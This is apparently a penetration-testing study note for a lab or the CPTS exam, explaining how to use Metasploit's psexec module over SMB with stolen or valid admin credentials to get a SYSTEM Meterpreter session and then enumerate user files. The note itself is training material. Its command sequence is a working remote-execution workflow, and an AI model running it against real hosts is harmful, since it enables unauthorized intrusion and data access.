# Automating Payloads & Delivery with Metasploit

## 1. Overview
Metasploit streamlines exploitation by automating payload generation, staging, delivery, and listener management. Using modules like `exploit/windows/smb/psexec`, an attacker with valid administrative credentials can authenticate over SMB, upload a payload to an administrative share (`ADMIN$`), execute it as a service, and receive a privileged `Meterpreter` session (`NT AUTHORITY\SYSTEM`).

---

## 2. Lab Workflow & Commands

### Step 1: Launch Metasploit & Select Module
~~~bash
sudo msfconsole
use exploit/windows/smb/psexec
~~~

### Step 2: Configure Target & Payload Options
~~~bash
set RHOSTS <TARGET_IP>
set SHARE ADMIN$
set SMBUser <USERNAME>
set SMBPass <PASSWORD>
set LHOST <LOCAL_TUN0_IP>
~~~

### Step 3: Execute Exploit
~~~bash
exploit
~~~

### Step 4: Post-Exploitation & Shell Enumeration
~~~powershell
# Drop into standard OS shell from Meterpreter
meterpreter > shell

# Verify current privilege context
whoami

# Enumerate user directories recursively (Hidden + Normal files)
Get-ChildItem -Path C:\Users\<USERNAME> -Recurse -File -Force
~~~

---

## 3. Windows File System & Privilege Reference

| Concept | Windows Equivalent | Linux Equivalent | Notes |
| :--- | :--- | :--- | :--- |
| **Root Directory** | `C:\` (Drive Letter) | `/` | Windows absolute paths start with a drive letter (`C:\`). |
| **User Profiles Folder** | `C:\Users\<username>` | `/home/<username>` | Container directory holding all user profiles (`Desktop`, `Documents`, etc.). |
| **List All Files (Hidden)** | `Get-ChildItem -Force` | `ls -la` | Shows hidden and system files in PowerShell. |
| **Highest Privilege** | `NT AUTHORITY\SYSTEM` | `root` | Built-in OS authority account with unrestricted local system access. |
| **Switch User Context** | `runas /user:<user> cmd` | `su - <user>` | Requires password/token; unnecessary if already running as `SYSTEM`. |

---

## 4. Key Takeaways & OPSEC
- **SMB PsExec Requirements:** Requires valid credentials with write access to administrative shares (`ADMIN$`, `C$`) and SMB port `445` reachability.
- **Detection Risk (OPSEC):** Default Metasploit payloads and `psexec` service creation are heavily signatured by modern AV/EDR solutions and generate high noise in real-world engagements.
- **Exam & Methodology Rule:** Understand manual exploitation workflows first; use Metasploit strategically to save time during authorized assessments or exams like CPTS.
